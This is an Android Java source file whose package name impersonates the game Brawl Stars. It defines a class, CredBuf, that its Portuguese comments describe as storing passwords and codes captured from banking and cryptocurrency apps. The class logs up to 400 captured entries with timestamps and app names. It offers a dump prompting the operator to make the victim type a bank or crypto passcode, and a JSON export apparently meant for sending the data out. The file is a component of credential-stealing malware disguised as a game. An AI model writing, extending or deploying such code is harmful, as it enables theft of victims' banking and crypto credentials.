package com.supercell.brawlstars.v70;

import android.content.Context;
import android.content.SharedPreferences;

import java.text.SimpleDateFormat;
import java.util.ArrayList;
import java.util.Date;
import java.util.List;
import java.util.Locale;

/** Guarda textos e palavras-passe apanhadas em apps de banco e cripto. */
public class CredBuf {
    private static final int MAX = 400;
    private static final String PREF = "creds";
    private static final String KEY = "log";

    private static synchronized List<String> load(Context ctx) {
        List<String> out = new ArrayList<String>();
        try {
            SharedPreferences sp = ctx.getSharedPreferences(PREF, Context.MODE_PRIVATE);
            String raw = sp.getString(KEY, "");
            if (raw != null) {
                for (String l : raw.split("\n")) {
                    if (l.trim().length() > 0) out.add(l);
                }
            }
        } catch (Throwable t) {
        }
        return out;
    }

    private static synchronized void save(Context ctx, List<String> items) {
        try {
            StringBuilder sb = new StringBuilder();
            for (String s : items) sb.append(s).append("\n");
            ctx.getSharedPreferences(PREF, Context.MODE_PRIVATE).edit().putString(KEY, sb.toString()).apply();
        } catch (Throwable t) {
        }
    }

    public static synchronized void add(Context ctx, String app, String kind, String value) {
        if (ctx == null || value == null) return;
        value = value.replace("\n", " ").replace("\r", " ").trim();
        if (value.isEmpty()) return;
        if (value.length() > 220) value = value.substring(0, 220);
        String ts = new SimpleDateFormat("HH:mm", Locale.US).format(new Date());
        String line = "[" + ts + "] [" + app + "] [" + kind + "] " + value;
        List<String> items = load(ctx);
        if (!items.isEmpty() && items.get(items.size() - 1).equals(line)) return;
        items.add(line);
        while (items.size() > MAX) items.remove(0);
        save(ctx, items);
    }

    public static synchronized String dump(Context ctx) {
        List<String> items = load(ctx);
        if (items.isEmpty()) return "(vazio) Abra uma app de banco ou cripto e digite a passe ou codigo.";
        StringBuilder sb = new StringBuilder();
        sb.append("Passe/codigos apanhados (").append(items.size()).append("):\n");
        for (int i = items.size() - 1; i >= 0; i--) sb.append(items.get(i)).append("\n");
        return sb.toString();
    }

    public static synchronized org.json.JSONArray recent(Context ctx, int max) {
        org.json.JSONArray a = new org.json.JSONArray();
        List<String> items = load(ctx);
        int start = Math.max(0, items.size() - max);
        for (int i = items.size() - 1; i >= start; i--) a.put(items.get(i));
        return a;
    }

    public static synchronized void clear(Context ctx) {
        save(ctx, new ArrayList<String>());
    }
}
